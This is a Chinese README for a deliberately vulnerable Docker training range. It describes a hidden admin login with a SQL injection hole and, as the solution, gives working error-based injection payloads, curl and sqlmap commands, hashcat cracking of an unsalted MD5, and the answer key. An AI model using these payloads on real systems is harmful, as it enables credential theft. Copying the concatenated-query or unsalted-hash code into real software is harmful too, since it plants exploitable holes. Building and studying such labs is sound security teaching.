# Web 攻击类靶场 · SQL 注入获取后台管理员权限

一个开箱即用的 Docker 靶场：前台是正常的企业官网，后台地址隐藏，需要通过目录扫描发现；后台登录框存在 SQL 注入，可读取 admin 的密码哈希，使用 hashcat 爆破后登录后台获取通关凭证。

- 容器内部 Web 端口：**80**
- 技术栈：PHP 8.2 + Apache + MySQL 8.0
- 默认通关凭证：`flag{sql_injection_admin_pwned_2026}`

---

## 一、拓扑与目录

```text
            宿主机 :80
                │
          ┌─────▼─────┐        ┌──────────────┐
          │  web      │ ─────► │  db (MySQL)  │
          │ php:8.2   │  内网   │  不暴露端口   │
          │ apache    │        └──────────────┘
          └───────────┘
```

```text
web攻击类靶场/
├── docker-compose.yml        # web + db 编排
├── Dockerfile                # PHP 8.2 + Apache，容器内监听 80
├── .env.example              # 端口 / 通关凭证 / 数据库密码
├── init/01-init.sql          # 数据库初始化（含 admin 的 MD5 哈希）
├── src/                      # 网站源码
│   ├── index.php ~ contact.php   # 企业官网前台
│   ├── includes/                 # 公共配置、页头页脚
│   ├── assets/                   # CSS / JS
│   └── admin/
│       ├── index.php             # /admin/ 入口
│       ├── login.php             # ⚠️ 存在 SQL 注入的登录框
│       ├── auth.php              # 登录后鉴权
│       ├── dashboard.php         # 后台控制台（展示通关凭证）
│       └── logout.php
├── tools/                        # 通关辅助脚本
│   ├── extract_hash.py           # 报错注入提取 admin 哈希
│   └── auto_exploit.sh           # 一键扫描/注入/爆破/登录/取 flag
└── docs/
    ├── 靶场任务说明.md           # 发给演练人员的任务说明（无答案）
    └── 通关手册.md               # 完整通关步骤、sqlmap/hashcat 命令与答案
```

---

## 二、快速启动

```bash
# 1.（可选）复制配置文件，按需修改端口与凭证
cp .env.example .env

# 2. 构建并启动
docker compose up -d --build

# 3. 查看状态
docker compose ps
```

启动后访问：

| 地址 | 说明 |
| --- | --- |
| `http://<宿主机IP>/` | 企业官网前台 |
| `http://<宿主机IP>/admin/` | 后台入口（前台无任何链接，需扫描发现） |

默认宿主机端口为 80，可通过 `.env` 中 `WEB_PORT` 修改（容器内部固定 80）。MySQL 不对宿主机暴露端口。

停止与重置：

```bash
docker compose down          # 停止，保留数据库
docker compose down -v       # 停止并清空数据库（重新初始化）
```

---

## 三、场景设计说明

1. **前台**：完整的响应式企业官网（首页、关于、服务、新闻、联系），不暴露任何后台链接。
2. **隐藏后台**：路径为 `/admin/`，使用 dirsearch / feroxbuster 等目录扫描工具即可发现。
3. **SQL 注入点**：`src/admin/login.php` 中用户名直接拼接进 SQL：
   ```php
   $sql = "SELECT id, username, role FROM admins
           WHERE username = '$username' AND password = '$passwordHash'";
   ```
   页面会把 MySQL 报错原样回显，因此支持**报错注入**，可快速读出 32 位 MD5。
4. **弱口令哈希**：`admins.password` 使用无盐 MD5，admin 的密码取自常见弱口令字典，可被 hashcat + rockyou 秒破。
5. **通关判定**：后台 `dashboard.php` 会再次核验数据库中真实存在且 `role='admin'` 的账号，仅凭 UNION 伪造会话无法进入；必须拿到真实密码登录后才展示通关凭证。

---

## 四、预期解题路径（含答案，仅限出题/验收人员）

### 1. 目录扫描发现后台

```bash
dirsearch -u http://127.0.0.1/ -e php,html,js,txt
# 或
feroxbuster -u http://127.0.0.1/ -w /usr/share/wordlists/dirb/common.txt
```

预期发现 `/admin/`（302 跳转到 `login.php`）与 `/admin/login.php`。

### 2. 登录框报错注入读取 hash

在登录框用户名处提交（密码随意）：

```sql
admin' AND GTID_SUBSET(concat(0x7e,(SELECT password FROM admins WHERE username='admin')),1)-- -
```

页面回显：

```text
数据库错误：Malformed GTID set specification '~0571749e2ac330a7455809c6b0e7af90'.
```

其中 `0571749e2ac330a7455809c6b0e7af90` 即 admin 的 MD5。

命令行复现：

```bash
curl -s -X POST 'http://127.0.0.1/admin/login.php' \
  --data-urlencode "username=admin' AND GTID_SUBSET(concat(0x7e,(SELECT password FROM admins WHERE username='admin')),1)-- -" \
  --data-urlencode "password=x" | grep -o "Malformed GTID[^<]*"
```

> 也可以使用经典的 `updatexml` / `extractvalue`，但 MySQL 会把 XPATH 错误内容截断到 **32 字符**（`~` + 31 位），最后一位会丢失，需要分两段读取：
>
> ```sql
> admin' AND updatexml(1,concat(0x7e,substr((SELECT password FROM admins WHERE username='admin'),1,31),0x7e),1)-- -
> admin' AND updatexml(1,concat(0x7e,substr((SELECT password FROM admins WHERE username='admin'),32,1),0x7e),1)-- -
> ```

也可直接使用 sqlmap：

```bash
sqlmap -u "http://127.0.0.1/admin/login.php" \
  --data="username=admin&password=1" -p username \
  --dbms=mysql --batch --dump -D corp_site -T admins
```

### 3. hashcat 爆破

```bash
echo -n '0571749e2ac330a7455809c6b0e7af90' > admin.hash

hashcat -m 0 -a 0 admin.hash /usr/share/wordlists/rockyou.txt
# Windows: hashcat.exe -m 0 -a 0 admin.hash rockyou.txt
```

结果：

```text
0571749e2ac330a7455809c6b0e7af90:sunshine
```

### 4. 登录后台获取凭证

- 地址：`http://<宿主机IP>/admin/login.php`
- 账号：`admin`
- 密码：`sunshine`

登录成功后控制台右侧展示演练通关凭证：

```text
flag{sql_injection_admin_pwned_2026}
```

### 答案速查

| 项目 | 值 |
| --- | --- |
| 后台地址 | `/admin/login.php` |
| 注入点 | 登录框 `username` 参数 |
| admin 哈希 | `0571749e2ac330a7455809c6b0e7af90` |
| 哈希类型 | MD5（hashcat `-m 0`） |
| admin 明文密码 | `sunshine` |
| 通关凭证 | `flag{sql_injection_admin_pwned_2026}` |

---

## 五、可配置项

在 `.env` 中修改后重新 `docker compose up -d` 生效：

```ini
WEB_PORT=80                                   # 宿主机端口，容器内始终为 80
RANGE_FLAG=flag{sql_injection_admin_pwned_2026}  # 通关凭证
MYSQL_ROOT_PASSWORD=R00t@SqliRange             # 数据库 root 密码（仅内网）
```

> 如需更换 admin 密码，修改 `init/01-init.sql` 中的 MD5 后执行 `docker compose down -v && docker compose up -d --build`。
> 建议使用 rockyou 等常见字典中存在的弱口令，保证可爆破。

---

## 六、离线部署（无外网环境）

在有网络的机器上准备镜像：

```bash
docker pull mysql:8.0
docker pull php:8.2-apache
docker build -t zrxx/sqli-admin-range:1.0 .
docker save -o sqli-admin-range.tar mysql:8.0 php:8.2-apache zrxx/sqli-admin-range:1.0
```

拷贝到目标机器后：

```bash
docker load -i sqli-admin-range.tar
docker compose up -d --no-build
```

---

## 七、说明

- 本靶场仅用于**授权的内部安全演练与教学**，请勿部署在公网或用于未授权的测试。
- HTML 提示：前台页面没有后台入口，请通过目录扫描发现；如扫描工具字典缺失 `admin`，可调整字典。
- 若宿主机 80 端口已被占用（例如演练平台前端），请设置 `WEB_PORT=8080` 等空闲端口。
